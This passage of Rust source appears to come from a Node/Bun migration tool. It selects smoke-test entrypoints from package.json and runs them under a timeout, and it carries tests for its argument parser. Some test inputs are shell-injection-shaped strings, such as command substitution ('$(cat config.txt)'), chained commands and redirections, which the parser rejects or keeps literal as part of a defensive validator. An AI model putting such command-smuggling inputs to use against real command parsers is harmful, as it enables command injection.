                "runtime smoke cannot preserve scripts.{script_name}: {reason}; provide a direct native invocation or an explicit migration test inventory"
            )
        })?;
        return Ok(MigrationRuntimeSmokePlan {
            project_root: project_root.clone(),
            working_dir: manifest_dir.to_owned(),
            manifest_path: Some(manifest_path.clone()),
            manifest_display,
            script_guard: scripts.cloned(),
            steps: parsed
                .steps
                .into_iter()
                .map(PlannedSmokeStep::Script)
                .collect(),
        });
    }

    anyhow::ensure!(
        exports.is_none(),
        "package exports exposes only subpaths; declare a smoke script or an explicit migration test inventory"
    );
    for fallback_entry in [
        "index.js",
        "index.mjs",
        "index.cjs",
        "src/index.js",
        "src/index.mjs",
        "src/index.cjs",
        "dist/index.js",
        "dist/index.mjs",
        "dist/index.cjs",
        "index.ts",
        "index.mts",
        "index.cts",
        "index.tsx",
        "index.jsx",
        "src/index.ts",
        "src/index.mts",
        "src/index.cts",
        "src/index.tsx",
        "src/index.jsx",
        "dist/index.ts",
        "dist/index.mts",
        "dist/index.cts",
        "dist/index.tsx",
        "dist/index.jsx",
    ] {
        if let Some(target) = build_runtime_smoke_target(
            &project_root,
            manifest_dir,
            &manifest_display,
            "default_entry",
            fallback_entry,
        ) {
            return Ok(MigrationRuntimeSmokePlan::single(target));
        }
    }

    anyhow::bail!(
        "no runnable JavaScript/TypeScript target app entrypoint found for transformed-runtime smoke validation under {}",
        project_path.display()
    )
}

/// Select one public entry for direct-file smoke. This does not exercise a
/// consumer importing/requiring the package. Prefer the product's import
/// conditions, then try require conditions only when the import is unexported.
/// A selected but missing/invalid target must never trigger a different probe.
fn select_export_smoke_target(
    project_root: &Path,
    manifest_dir: &Path,
    manifest_display: &str,
    manifest_raw: &str,
) -> anyhow::Result<MigrationRuntimeSmokeTarget> {
    use crate::supply_chain::module_resolution_graph::package_targets::{MapKind, PackageMap};

    // Condition order is significant. Parse the original bytes instead of
    // reconstructing JSON from a serde_json::Value with sorted map keys.
    let map = PackageMap::parse(manifest_raw)?;
    for mode in ["import", "require"] {
        let select = |extra: &[&str]| {
            let mut conditions = vec!["node".to_owned(), mode.to_owned()];
            conditions.extend(extra.iter().map(|name| (*name).to_owned()));
            map.select(MapKind::Exports, ".", &conditions)
        };
        let baseline = select(&[]);
        // Node versions/builds differ on these standard conditions. A direct
        // file smoke cannot represent an ambiguous consumer entry. Compare
        // selected paths, allowing differently named branches to share a file.
        for extra in [
            &["node-addons"][..],
            &["module-sync"][..],
            &["node-addons", "module-sync"][..],
        ] {
            let variant = select(extra);
            anyhow::ensure!(
                baseline.as_ref().map(|s| &s.target).map_err(|e| e.code)
                    == variant.as_ref().map(|s| &s.target).map_err(|e| e.code),
                "package exports[{mode}] depends on Node condition(s) {}; declare an explicit smoke script or migration test inventory",
                extra.join(", ")
            );
        }
        let selection = match baseline {
            Ok(selection) => selection,
            Err(error) if mode == "import" && error.code == "ERR_PACKAGE_PATH_NOT_EXPORTED" => {
                continue;
            }
            Err(error) => return Err(error.into()),
        };
        let base = url::Url::from_directory_path(manifest_dir).map_err(|()| {
            anyhow::anyhow!("cannot represent the package directory as a file URL")
        })?;
        let url = base.join(&selection.target)?;
        anyhow::ensure!(
            url.query().is_none() && url.fragment().is_none(),
            "runtime smoke cannot preserve the root export URL query or fragment; provide a migration test inventory"
        );
        let target = url
            .to_file_path()
            .map_err(|()| anyhow::anyhow!("root export must be a local file URL"))?;
        let entry_path = resolve_existing_graph_file(project_root, &target)
            .filter(|entry| entry.starts_with(manifest_dir))
            .ok_or_else(|| {
                anyhow::anyhow!(
                    "package exports[{mode}] target {:?} is not an exact contained runnable file",
                    selection.target
                )
            })?;
        let entry_display = relative_display(project_root, &entry_path);
        return Ok(MigrationRuntimeSmokeTarget {
            entry_path,
            working_dir: manifest_dir.to_path_buf(),
            invocation: SmokeInvocation::File,
            guest_args: Vec::new(),
            display: format!("{manifest_display}:exports[{mode}] -> {entry_display}"),
        });
    }
    anyhow::bail!("no import or require condition selects a public root export")
}

fn build_runtime_smoke_target(
    project_root: &Path,
    manifest_dir: &Path,
    manifest_display: &str,
    label: &str,
    entry_path: &str,
) -> Option<MigrationRuntimeSmokeTarget> {
    let entry_path = resolve_runtime_smoke_entry_path(project_root, manifest_dir, entry_path)?;
    let entry_display = relative_display(project_root, &entry_path);
    Some(MigrationRuntimeSmokeTarget {
        working_dir: manifest_dir.to_path_buf(),
        entry_path,
        invocation: SmokeInvocation::File,
        guest_args: Vec::new(),
        display: format!("{manifest_display}:{label} -> {entry_display}"),
    })
}

fn resolve_runtime_smoke_entry_path(
    project_root: &Path,
    manifest_dir: &Path,
    entry_path: &str,
) -> Option<PathBuf> {
    let entry = Path::new(entry_path);
    if entry_path.trim().is_empty() || entry.is_absolute() {
        return None;
    }

    let candidate = manifest_dir.join(entry);
    resolve_migration_source_path(project_root, &candidate)
}

fn canonicalize_project_package_manifest_path(
    project_root: &Path,
    manifest_path: &Path,
    operation: &str,
) -> anyhow::Result<PathBuf> {
    let canonical_manifest = std::fs::canonicalize(manifest_path).map_err(|err| {
        anyhow::anyhow!(
            "failed canonicalizing {} package manifest {}: {err}",
            operation,
            manifest_path.display()
        )
    })?;
    if !canonical_manifest.starts_with(project_root) {
        anyhow::bail!(
            "refusing to use {} package manifest outside project root {}: {}",
            operation,
            project_root.display(),
            canonical_manifest.display()
        );
    }
    if !canonical_manifest.is_file() {
        anyhow::bail!(
            "refusing to use non-file {} package manifest {}",
            operation,
            canonical_manifest.display()
        );
    }
    Ok(canonical_manifest)
}

fn select_smoke_package_manifest(project_path: &Path) -> anyhow::Result<PathBuf> {
    let root_manifest = project_path.join("package.json");
    if root_manifest.is_file() {
        return Ok(root_manifest);
    }

    let manifests: Vec<_> = collect_project_files(project_path)?
        .into_iter()
        .filter(|path| {
            path.file_name()
                .and_then(std::ffi::OsStr::to_str)
                .is_some_and(|name| name == "package.json")
        })
        .collect();
    let directories: BTreeSet<_> = manifests
        .iter()
        .filter_map(|manifest| manifest.parent().map(Path::to_path_buf))
        .collect();
    let roots: Vec<_> = manifests
        .iter()
        .filter(|manifest| {
            manifest.parent().is_some_and(|directory| {
                !directory
                    .ancestors()
                    .skip(1)
                    .any(|ancestor| directories.contains(ancestor))
            })
        })
        .collect();
    match roots.as_slice() {
        [manifest] => Ok((*manifest).clone()),
        [] => {
            anyhow::bail!(
                "no package.json found for transformed-runtime smoke validation under {}",
                project_path.display()
            );
        }
        _ => {
            anyhow::bail!(
                "multiple independent package roots under {}; select one project directory explicitly (including {} and {})",
                project_path.display(),
                relative_display(project_path, roots[0]),
                relative_display(project_path, roots[1])
            );
        }
    }
}

#[cfg(test)]
mod native_migration_smoke_command_tests {
    use super::*;

    #[test]
    fn npm_delegation_selects_declared_terminal_script_and_preserves_guest_options() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("app.js"), "console.log('selected');").unwrap();
        std::fs::write(dir.path().join("other.js"), "throw Error('wrong main');").unwrap();
        let mut manifest = serde_json::json!({
            "main": "other.js",
            "scripts": {"test": "npm run check -- --json ''", "check": "node app.js"}
        });
        for terminal in ["node app.js", "franken-node run --console-only app.js --"] {
            manifest["scripts"]["check"] = terminal.into();
            std::fs::write(dir.path().join("package.json"), manifest.to_string()).unwrap();
            let target = select_migration_runtime_smoke_target(dir.path()).unwrap();
            assert!(
                target
                    .display
                    .contains("scripts.test -> scripts.check -> app.js")
            );
            assert_eq!(target.guest_args, ["--json", ""]);
            let command =
                native_migration_smoke_command(Path::new("/trusted/native"), &target).unwrap();
            assert!(
                command
                    .get_args()
                    .map(|s| s.to_str().unwrap())
                    .collect::<Vec<_>>()
                    .ends_with(&["--", "--json", ""])
            );
        }
    }

    #[test]
    fn literal_script_arguments_preserve_quotes_empty_values_and_guest_separators() {
        let expected = ["--mode", "test value", "", "--", "--runtime", "bun"];
        for command in [
            "node app.ts --mode 'test value' '' -- --runtime bun",
            "bun -- app.ts --mode \"test value\" '' -- --runtime bun",
            "franken-node run --console-only app.ts -- --mode 'test value' '' -- --runtime bun",
            "franken-node run app.ts --json -- --mode 'test value' '' -- --runtime bun",
        ] {
            let (entry, arguments) = parse_migration_smoke_invocation(command).unwrap();
            assert_eq!(entry, "app.ts");
            assert_eq!(arguments, expected, "{command}");
        }
        let (_, arguments) = parse_migration_smoke_invocation(
            "node app.js 'literal;|&' '$(not-a-command)' '$HOME' escaped\\ value \"a\\\"b\"",
        )
        .unwrap();
        assert_eq!(
            arguments,
            [
                "literal;|&",
                "$(not-a-command)",
                "$HOME",
                "escaped value",
                "a\"b"
            ]
        );
        let (entry, arguments) = parse_migration_smoke_invocation(
            r#"node app""'.ts' pre'fix'" suffix" a\\b "a\qb" '\literal\path'"#,
        )
        .unwrap();
        assert_eq!(entry, "app.ts");
        assert_eq!(
            arguments,
            ["prefix suffix", "a\\b", "a\\qb", "\\literal\\path"]
        );
        assert_eq!(
            parse_migration_smoke_invocation("franken-node run app.js -- --")
                .unwrap()
                .1,
            ["--"]
        );
    }

    #[test]
    fn runtime_separator_semantics_match_real_node_and_bun_before_and_after_rewrite() {
        let project = tempfile::tempdir().unwrap();
        let entry = "./-arguments.js";
        std::fs::write(
            project.path().join("-arguments.js"),
            "console.log(JSON.stringify(process.argv.slice(2)));\n",
        )
        .unwrap();
        let cases: &[&[&str]] = &[
            &[],
            &["--"],
            &["--", "alpha"],
            &["--", "--"],
            &["--", "--", "alpha"],
            &["--", "--", "--", "alpha"],
            &["alpha", "--", "beta"],
            &["", "--", "alpha"],
            &["--mode", "test value", "", "--"],
        ];
        for runtime in ["node", "bun"] {
            for pre_entry_separator in [false, true] {
                for guest in cases {
                    let mut reference = Command::new(runtime);
                    reference.current_dir(project.path());
                    let mut script = runtime.to_owned();
                    if pre_entry_separator {
                        reference.arg("--");
                        script.push_str(" --");
                    }
                    reference.arg(entry).args(*guest);
                    script.push(' ');
                    script.push_str(entry);
                    for argument in *guest {
                        script.push_str(" '");
                        script.push_str(&argument.replace('\'', "'\\''"));
                        script.push('\'');
                    }
                    let output = reference
                        .output()
                        .expect("real Node and Bun reference binaries required");
                    assert!(
                        output.status.success(),
                        "{script}: {}",
                        String::from_utf8_lossy(&output.stderr)
                    );
                    let observed: Vec<String> = serde_json::from_slice(&output.stdout).unwrap();
                    let (selected_entry, selected_args) =
                        parse_migration_smoke_invocation(&script).unwrap();
                    assert_eq!(selected_entry, entry);
                    assert_eq!(selected_args, observed, "original {script}");
                    let rewrite = classify_package_script_command("smoke", &script, Path::new("."))
                        .unwrap()
                        .unwrap();
                    let rewritten = rewrite.rewritten_command.unwrap();
                    let (_, migrated_args) = parse_migration_smoke_invocation(&rewritten).unwrap();
                    assert_eq!(migrated_args, observed, "rewritten {rewritten}");
                    let target = MigrationRuntimeSmokeTarget {
                        working_dir: project.path().to_path_buf(),
                        entry_path: project.path().join("-arguments.js"),
                        invocation: SmokeInvocation::File,
                        guest_args: migrated_args,
                        display: "reference argv".into(),
                    };
                    let native =
                        native_migration_smoke_command(Path::new("/trusted/native"), &target)
                            .unwrap();
                    let arguments: Vec<_> = native
                        .get_args()
                        .map(|value| value.to_str().unwrap())
                        .collect();
                    let passed = arguments
                        .iter()
                        .position(|value| *value == "--")
                        .map_or(&[][..], |index| &arguments[index + 1..]);
                    assert_eq!(passed, observed, "native invocation for {script}");
                }
            }
        }
        for runtime in ["node", "bun"] {
            assert!(
                parse_migration_smoke_invocation(&format!("{runtime} -- -arguments.js")).is_err()
            );
        }
        assert!(
            classify_package_script_command("smoke", "bun app.ts $FIRST remaining", Path::new("."))
                .is_err()
        );
    }

    #[test]
    fn smoke_invocation_refuses_unrepresented_shell_environment_and_runtime_controls() {
        for command in [
            "",
            "NODE_ENV=production node app.js",
            "env NODE_ENV=production node app.js",
            "cross-env NODE_ENV=production node app.js",
            "npx node app.js",
            "npm exec -- node app.js",
            "node --loader ts-node/esm app.ts",
            "bun --preload hook.ts app.ts",
            "node app.js $MODE",
            "node app.js *.json",
            "node app.js && echo done",
            "echo setup && node app.js",
            "node app.js | cat",
            "node app.js; echo done",
            "node app.js > output.txt",
            "node app.js &",
            "node app.js $(cat config.txt)",
            "node app.js \"unterminated",
            "node ../outside.js",
            "node types.d.ts",
            "node \"'app.ts'\"",
            "franken-node app.js",
            "franken-node run --policy strict app.js",
            "franken-node run --runtime bun app.js",
            "franken-node run app.js --config other.toml",
            "franken-node run app.js guest-without-separator",
            "franken-node run --json --console-only app.js",
            "franken-node run --json app.js --json",
        ] {
            assert!(
                parse_migration_smoke_invocation(command).is_err(),
                "{command}"
            );
        }
    }

    #[test]
    fn smoke_command_keeps_guest_flags_after_its_pinned_native_arguments() {
        let target = MigrationRuntimeSmokeTarget {
            working_dir: PathBuf::from("/workspace/project"),
            entry_path: PathBuf::from("/workspace/project/app.ts"),
            invocation: SmokeInvocation::File,
            guest_args: ["--runtime", "bun", "--engine-bin", "foreign", "", "--"]
                .map(str::to_owned)
                .to_vec(),
            display: "fixture".into(),
        };
        let command =
            native_migration_smoke_command(Path::new("/trusted/native"), &target).unwrap();
        let arguments: Vec<_> = command
            .get_args()
            .map(|value| value.to_str().unwrap())
            .collect();
        assert_eq!(
            arguments,
            [
                "run",
                "./app.ts",
                "--runtime",
                "franken-engine",
                "--engine-bin",
                "/trusted/native",
                "--json",
                "--",
                "--runtime",
                "bun",
                "--engine-bin",
                "foreign",
                "",
                "--",
            ]
        );
    }

    #[test]
    fn script_smoke_selection_keeps_arguments_before_and_after_rewriting() {
        let root = tempfile::tempdir().unwrap();
        std::fs::write(root.path().join("app.ts"), "console.log('ready');\n").unwrap();
        for command in [
            "bun app.ts --mode 'test value' '' --",
            "franken-node run --console-only app.ts -- --mode 'test value' '' --",
        ] {
            std::fs::write(
                root.path().join("package.json"),
                serde_json::json!({
                    "name":"literal-smoke", "scripts":{"smoke":command}
                })
                .to_string(),
            )
            .unwrap();
            let selected = select_migration_runtime_smoke_target(root.path()).unwrap();
            assert!(selected.display.contains("scripts.smoke"));
            assert_eq!(selected.guest_args, ["--mode", "test value", "", "--"]);
        }
        std::fs::write(
            root.path().join(" app.ts"),
            "console.log('quoted entry');\n",
        )
        .unwrap();
        std::fs::write(
            root.path().join("package.json"),
            serde_json::json!({
                "name":"quoted-entry", "scripts":{"smoke":"bun ' app.ts' literal"}
            })
            .to_string(),
        )
        .unwrap();
        let selected = select_migration_runtime_smoke_target(root.path()).unwrap();
        assert_eq!(
            selected.entry_path,
            root.path().join(" app.ts").canonicalize().unwrap()
        );
        assert_eq!(selected.guest_args, ["literal"]);
        let command =
            native_migration_smoke_command(Path::new("/trusted/native"), &selected).unwrap();
        assert_eq!(
            command.get_args().nth(1),
            Some(std::ffi::OsStr::new("./ app.ts"))
        );
    }

    #[test]
    fn explicit_script_semantics_cannot_be_silently_replaced_with_fallbacks() {
        let root = tempfile::tempdir().unwrap();
        std::fs::write(root.path().join("app.ts"), "console.log('ready');\n").unwrap();
        std::fs::write(
            root.path().join("index.js"),
            "console.log('wrong fallback');\n",
        )
        .unwrap();
        for name in ["smoke", "validate", "test", "start"] {
            for command in [
                "NODE_ENV=production node app.ts",
                "node --loader ts-node/esm app.ts",
                "echo setup && node app.ts",
                "node missing.ts",
                "external-test-runner",
            ] {
                std::fs::write(
                    root.path().join("package.json"),
                    serde_json::json!({
                        "name":"explicit-smoke", "scripts":{name:command}
                    })
                    .to_string(),
                )
                .unwrap();
                let error = select_migration_runtime_smoke_target(root.path())
                    .unwrap_err()
                    .to_string();
                assert!(error.contains(&format!("scripts.{name}")), "{error}");
            }
        }
        let mut scripts = serde_json::Map::new();
        scripts.insert("smoke".into(), "node --loader custom app.ts".into());
        for index in 0..MAX_FINDINGS_PER_CATEGORY + 1 {
            scripts.insert(format!("extra-{index}"), "node app.ts".into());
        }
        std::fs::write(
            root.path().join("package.json"),
            serde_json::json!({
                "name":"bounded-priority", "scripts":scripts
            })
            .to_string(),
        )
        .unwrap();
        let error = select_migration_runtime_smoke_target(root.path())
            .unwrap_err()
            .to_string();
        assert!(error.contains("scripts.smoke"), "{error}");
    }

    #[test]
    fn declared_validation_scripts_take_precedence_over_package_entries() {
        let root = tempfile::tempdir().unwrap();
        for name in ["library.js", "check.js", "server.js"] {
            std::fs::write(root.path().join(name), "console.log(42);").unwrap();
        }
        let select = |scripts: serde_json::Value| {
            std::fs::write(
                root.path().join("package.json"),
                serde_json::json!({"main":"library.js","scripts":scripts}).to_string(),
            )
            .unwrap();
            select_migration_runtime_smoke_target(root.path())
        };
        for name in ["smoke", "validate", "test"] {
            let selected =
                select(serde_json::json!({name:"node check.js expected","start":"node server.js"}))
                    .unwrap();
            assert!(
                selected
                    .display
                    .contains(&format!("scripts.{name} -> check.js"))
            );
            assert_eq!(selected.guest_args, ["expected"]);
            for bad in [
                serde_json::json!("node missing.js"),
                serde_json::json!(null),
                serde_json::json!(""),
            ] {
                assert!(
                    select(serde_json::json!({name:bad}))
                        .unwrap_err()
                        .to_string()
                        .contains(&format!("scripts.{name}"))
                );
            }
        }
        assert!(select(serde_json::json!({"smoke":"node --loader custom check.js","validate":"node check.js"}))
            .unwrap_err().to_string().contains("scripts.smoke"));
        assert!(
            select(serde_json::json!({"validate":"node missing.js","test":"node check.js"}))
                .unwrap_err()
                .to_string()
                .contains("scripts.validate")
        );
        assert!(
            select(serde_json::json!({"smoke":"node check.js","presmoke":"node setup.js"}))
                .unwrap_err()
                .to_string()
                .contains("scripts.presmoke")
        );
        let entry = select(serde_json::json!({"start":"node server.js"})).unwrap();
        assert!(entry.display.contains(":main -> library.js"));
    }

    #[test]
    fn selected_script_lifecycle_hooks_require_explicit_validation_coverage() {
        let root = tempfile::tempdir().unwrap();
        std::fs::write(root.path().join("app.js"), "console.log('ready');\n").unwrap();
        for hook in ["presmoke", "postsmoke"] {
            std::fs::write(
                root.path().join("package.json"),
                serde_json::json!({
                    "name":"lifecycle-smoke", "scripts":{"smoke":"node app.js",hook:"node setup.js"}
                })
                .to_string(),
            )
            .unwrap();
            let error = select_migration_runtime_smoke_target(root.path())
                .unwrap_err()
                .to_string();
            assert!(
                error.contains(&format!("lifecycle hook scripts.{hook}")),
                "{error}"
            );
        }
    }

    #[test]
    fn command_pins_native_engine_and_preserves_project_policy() {
        let executable = Path::new("renamed runtime");
        let target = MigrationRuntimeSmokeTarget {
            working_dir: PathBuf::from("project with spaces"),
            entry_path: PathBuf::from("project with spaces/app.js"),
            invocation: SmokeInvocation::File,
            guest_args: Vec::new(),
            display: "fixture".to_string(),
        };
        let command = native_migration_smoke_command(executable, &target).expect("relative target");
        let arguments: Vec<_> = command.get_args().collect();
        let expected: Vec<_> = [
            "run",
            "./app.js",
            "--runtime",
            "franken-engine",
            "--engine-bin",
            "renamed runtime",
            "--json",
        ]
        .into_iter()
        .map(std::ffi::OsStr::new)
        .collect();
        assert_eq!(command.get_program(), executable.as_os_str());
        assert_eq!(arguments, expected);
        assert_eq!(
            command.get_current_dir(),
            Some(target.working_dir.as_path())
        );
        assert!(command.get_envs().any(|(key, value)| {
            key == std::ffi::OsStr::new("FRANKEN_NODE_ALLOW_DEGRADED_RUNTIME_FALLBACK")
                && value.is_none()
        }));
    }

    #[test]
    fn absolute_smoke_target_is_rebased_without_changing_working_directory() {
        let target = MigrationRuntimeSmokeTarget {
            working_dir: PathBuf::from("/workspace/project"),
            entry_path: PathBuf::from("/workspace/project/src/app.js"),
            invocation: SmokeInvocation::File,
            guest_args: Vec::new(),
            display: "fixture".into(),
        };
        let command = native_migration_smoke_command(Path::new("/trusted/native"), &target)
            .expect("contained target");
        assert_eq!(
            command.get_args().nth(1),
            Some(std::ffi::OsStr::new("./src/app.js"))
        );
        assert_eq!(
            command.get_current_dir(),
            Some(target.working_dir.as_path())
        );
    }

    #[test]
    fn smoke_target_outside_working_directory_is_refused() {
        for entry in [
            "/outside/app.js",
            "/workspace/project/../app.js",
            "/workspace/project",
        ] {
            let target = MigrationRuntimeSmokeTarget {
                working_dir: PathBuf::from("/workspace/project"),
                entry_path: PathBuf::from(entry),
                invocation: SmokeInvocation::File,
                guest_args: Vec::new(),
                display: "fixture".into(),
            };
            assert!(native_migration_smoke_command(Path::new("/trusted/native"), &target).is_err());
        }
    }

    #[test]
    fn export_entry_smoke_agrees_with_real_node_on_ordered_import_and_require_targets() {
        let root = tempfile::tempdir().unwrap();
        let package = root.path().join("node_modules/export-smoke");
        std::fs::create_dir_all(&package).unwrap();
        for file in [
            "import entry.mjs",
            "require.cjs",
            "index.js",
            "fallback.cjs",
        ] {
            std::fs::write(package.join(file), format!("console.log({file:?});")).unwrap();
        }
        for (exports, mode, label, entry) in [
            (
                r#"{".":{"node":{"import":"./import%20entry.mjs","require":"./require.cjs"},"default":"./fallback.cjs"}}"#,
                "import",
                "exports[import]",
                "import entry.mjs",
            ),
            (
                r#"{"default":"./fallback.cjs","node":"./require.cjs"}"#,
                "import",
                "exports[import]",
                "fallback.cjs",
            ),
            (
                r#"{".":[{"browser":"./index.js"},{"require":"./require.cjs"}]}"#,
                "require",
                "exports[require]",
                "require.cjs",
            ),
            ("null", "import", "main", "index.js"),
            ("null", "require", "main", "index.js"),
        ] {
            std::fs::write(
                package.join("package.json"),
                format!(r#"{{"name":"export-smoke","main":"index.js","exports":{exports}}}"#),
            )
            .unwrap();
            let selected = select_migration_runtime_smoke_target(&package).unwrap();
            assert_eq!(
                selected.entry_path,
                package.join(entry).canonicalize().unwrap()
            );
            assert!(selected.display.contains(&format!("{label} -> {entry}")));
            let args = if mode == "import" {
                vec!["--input-type=module", "-e", "await import('export-smoke')"]
            } else {
                vec!["-e", "require('export-smoke')"]
            };
            let observed = Command::new("node")
                .args(args)
                .current_dir(root.path())
                .output()
                .unwrap();
            assert!(
                observed.status.success(),
                "{}",
                String::from_utf8_lossy(&observed.stderr)
            );
            assert_eq!(observed.stdout, format!("{entry}\n").as_bytes());
        }
    }

    #[test]
    fn missing_blocked_or_unrepresentable_export_never_smokes_a_private_index() {
        let root = tempfile::tempdir().unwrap();
        std::fs::create_dir(root.path().join("lib")).unwrap();
        for file in ["index.js", "lib/index.js", "other.js"] {
            std::fs::write(root.path().join(file), "console.log(42);").unwrap();
        }
        for exports in [
            r#"{".":{"import":"./other","require":"./other.js"}}"#,
            r#"{"default":"./lib"}"#,
            r#"{"import":null}"#,
            r#"{"browser":"./other.js"}"#,
            r#"{"./sub":"./other.js"}"#,
            r#""./other.js?worker""#,
            r#""./other.js#worker""#,
            r#""../outside.js""#,
            r#"{"node-addons":"./other.js","default":"./index.js"}"#,
            r#"{"module-sync":"./other.js","require":"./index.js"}"#,
            r#"{"node-addons":{"module-sync":"./other.js"},"default":"./index.js"}"#,
        ] {
            std::fs::write(
                root.path().join("package.json"),
                format!(r#"{{"exports":{exports}}}"#),
            )
            .unwrap();
            assert!(
                select_migration_runtime_smoke_target(root.path()).is_err(),
                "{exports}"
            );
        }
        std::fs::write(
            root.path().join("package.json"),
            r#"{"exports":{".":null},"scripts":{"test":"node other.js"}}"#,
        )
        .unwrap();
        assert!(
            select_migration_runtime_smoke_target(root.path())
                .unwrap()
                .display
                .contains("scripts.test")
        );
        std::fs::write(
            root.path().join("package.json"),
            r#"{"exports":{"./sub":"./other.js"},"scripts":{"build":"node index.js"}}"#,
        )
        .unwrap();
        assert!(select_migration_runtime_smoke_target(root.path()).is_err());
        std::fs::write(
            root.path().join("package.json"),
            r#"{"name":"tool","exports":{"./sub":"./other.js"},"bin":"other.js"}"#,
        )
        .unwrap();
        assert!(
            select_migration_runtime_smoke_target(root.path())
                .unwrap()
                .display
                .contains(":bin -> other.js")
        );
    }

    #[test]
    fn typed_smoke_selection_covers_manifest_scripts_and_fallbacks() {
        for extension in ["ts", "mts", "cts", "tsx", "jsx"] {
            for selector in [
                "main",
                "module",
                "exports",
                "bin",
                "script",
                "fallback",
                "directory",
            ] {
                let root = tempfile::tempdir().expect("typed project");
                std::fs::create_dir(root.path().join("src")).unwrap();
                let entry = format!("src/index.{extension}");
                std::fs::write(root.path().join(&entry), "console.log(42);\n").unwrap();
                let mut manifest = serde_json::json!({"name":"typed-smoke"});
                match selector {
                    "script" => {
                        manifest["scripts"] = serde_json::json!({"smoke":format!("bun {entry}")})
                    }
                    "fallback" => {}
                    "directory" => manifest["main"] = "src".into(),
                    "exports" => manifest["exports"] = format!("./{entry}").into(),
                    field => manifest[field] = entry.clone().into(),
                }
                std::fs::write(root.path().join("package.json"), manifest.to_string()).unwrap();
                let target = select_migration_runtime_smoke_target(root.path())
                    .unwrap_or_else(|error| panic!("{extension}/{selector}: {error}"));
                assert_eq!(
                    target.entry_path,
                    root.path().join(&entry).canonicalize().unwrap()
                );
                let command =
                    native_migration_smoke_command(Path::new("/trusted/native"), &target).unwrap();
                let app_arg = if selector == "bin" {
                    assert_eq!(
                        target.invocation,
                        SmokeInvocation::PackageBin("typed-smoke".into())
                    );
                    ".".to_owned()
                } else {
                    format!("./{entry}")
                };
                assert_eq!(
                    command.get_args().nth(1),
                    Some(std::ffi::OsStr::new(&app_arg))
                );
            }
        }
    }

    #[test]
    fn typed_smoke_selection_preserves_explicit_extensions_and_js_fallback_order() {
        let root = tempfile::tempdir().unwrap();
        for name in ["index.js", "index.ts", "app.custom.ts", "other.ts"] {
            std::fs::write(root.path().join(name), "console.log(42);\n").unwrap();
        }
        std::fs::write(root.path().join("package.json"), "{}").unwrap();
        let selected = select_migration_runtime_smoke_target(root.path()).unwrap();
        assert_eq!(
            selected.entry_path,
            root.path().join("index.js").canonicalize().unwrap()
        );
        let canonical = root.path().canonicalize().unwrap();
        assert_eq!(
            resolve_runtime_smoke_entry_path(&canonical, &canonical, "app.custom"),
            Some(canonical.join("app.custom.ts"))
        );
        assert_eq!(
            resolve_runtime_smoke_entry_path(&canonical, &canonical, "other.mts"),
            None
        );
    }

    #[test]
    fn declaration_files_are_not_smoke_or_package_script_entrypoints() {
        for extension in ["d.ts", "d.mts", "d.cts"] {
            let root = tempfile::tempdir().unwrap();
            let name = format!("index.{extension}");
            std::fs::write(root.path().join(&name), "declare const answer: number;\n").unwrap();
            std::fs::write(
                root.path().join("package.json"),
                serde_json::json!({"main":name,"scripts":{"smoke":format!("bun {name}")}})
                    .to_string(),
            )
            .unwrap();
            assert!(
                select_migration_runtime_smoke_target(root.path()).is_err(),
                "{name}"
            );
            assert!(
                classify_package_script_command("smoke", &format!("bun {name}"), Path::new("."))
                    .is_err()
            );
            assert!(!is_graph_source_file(Path::new(&name)));
        }
    }

    #[cfg(unix)]
    #[test]
    fn typed_smoke_and_graph_refuse_external_symlink_targets() {
        let root = tempfile::tempdir().unwrap();
        let outside = tempfile::tempdir().unwrap();
        std::fs::write(outside.path().join("index.ts"), "console.log('outside');\n").unwrap();
        std::os::unix::fs::symlink(
            outside.path().join("index.ts"),
            root.path().join("index.ts"),
        )
        .unwrap();
        std::fs::write(root.path().join("package.json"), r#"{"main":"index.ts"}"#).unwrap();
        assert!(select_migration_runtime_smoke_target(root.path()).is_err());
        assert!(
            collect_module_graph_files(root.path(), vec![root.path().join("index.ts")]).is_err()
        );
    }
}

#[cfg(target_os = "linux")]
#[allow(dead_code)]
fn run_command_with_timeout(command: &mut Command, timeout: Duration) -> anyhow::Result<Output> {
    smoke_supervisor::run_command_with_timeout(
        command,
        timeout,
        MIGRATION_RUNTIME_PIPE_DRAIN_TIMEOUT,
    )
}

#[cfg(not(target_os = "linux"))]
fn run_command_with_timeout(command: &mut Command, timeout: Duration) -> anyhow::Result<Output> {
    command
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    #[cfg(unix)]
    command.process_group(0);

    let mut child = command
        .spawn()
        .map_err(|err| anyhow::anyhow!("failed launching runtime smoke command: {err}"))?;
    let stdout = child
        .stdout
        .take()
        .ok_or_else(|| anyhow::anyhow!("runtime smoke stdout pipe unavailable"))?;
    let stderr = child
        .stderr
        .take()
        .ok_or_else(|| anyhow::anyhow!("runtime smoke stderr pipe unavailable"))?;
    let stdout_reader = spawn_pipe_reader(stdout, "stdout");
    let stderr_reader = spawn_pipe_reader(stderr, "stderr");
    let started = Instant::now();

    loop {
        if let Some(status) = child
            .try_wait()
            .map_err(|err| anyhow::anyhow!("failed polling runtime smoke command: {err}"))?
        {
            let (stdout, stderr) = match collect_runtime_smoke_output(
                stdout_reader,
                stderr_reader,
                MIGRATION_RUNTIME_PIPE_DRAIN_TIMEOUT,
            ) {
                Ok(output) => output,
                Err(err) => {
                    if let Err(term_err) = terminate_runtime_smoke_process_tree(&mut child) {
                        return Err(anyhow::anyhow!(
                            "runtime smoke command exited but output pipes remained open: {err}; \
                            additionally, process termination failed: {term_err}"
                        ));
                    }
                    return Err(anyhow::anyhow!(
                        "runtime smoke command exited but output pipes remained open: {err}"
                    ));
                }
            };
            return Ok(Output {
                status,
                stdout,
                stderr,
            });
        }

        if started.elapsed() >= timeout {
            drop(stdout_reader);
            drop(stderr_reader);

            if let Err(term_err) = terminate_runtime_smoke_process_tree(&mut child) {
                anyhow::bail!(
                    "runtime smoke command timed out after {}ms; additionally, process termination failed: {term_err}",
                    timeout.as_millis()
                );
            }

            anyhow::bail!(
                "runtime smoke command timed out after {}ms",
                timeout.as_millis()
            );
        }

        thread::sleep(crate::config::timeouts::MIGRATION_RUNTIME_POLL_INTERVAL);
    }
}

#[cfg(not(target_os = "linux"))]
fn spawn_pipe_reader(
    reader: impl Read + Send + 'static,
    label: &'static str,
) -> RuntimeSmokePipeReader {
    let (sender, receiver) = mpsc::channel();
    thread::spawn(move || {
        let _ = sender.send(read_to_end(reader));
    });
    RuntimeSmokePipeReader { label, receiver }
}

// Keep runtime-controlled output bounded independently for stdout and stderr.
// Overflow is an error, never a truncated stream that could produce a PASS.
#[cfg(not(target_os = "linux"))]
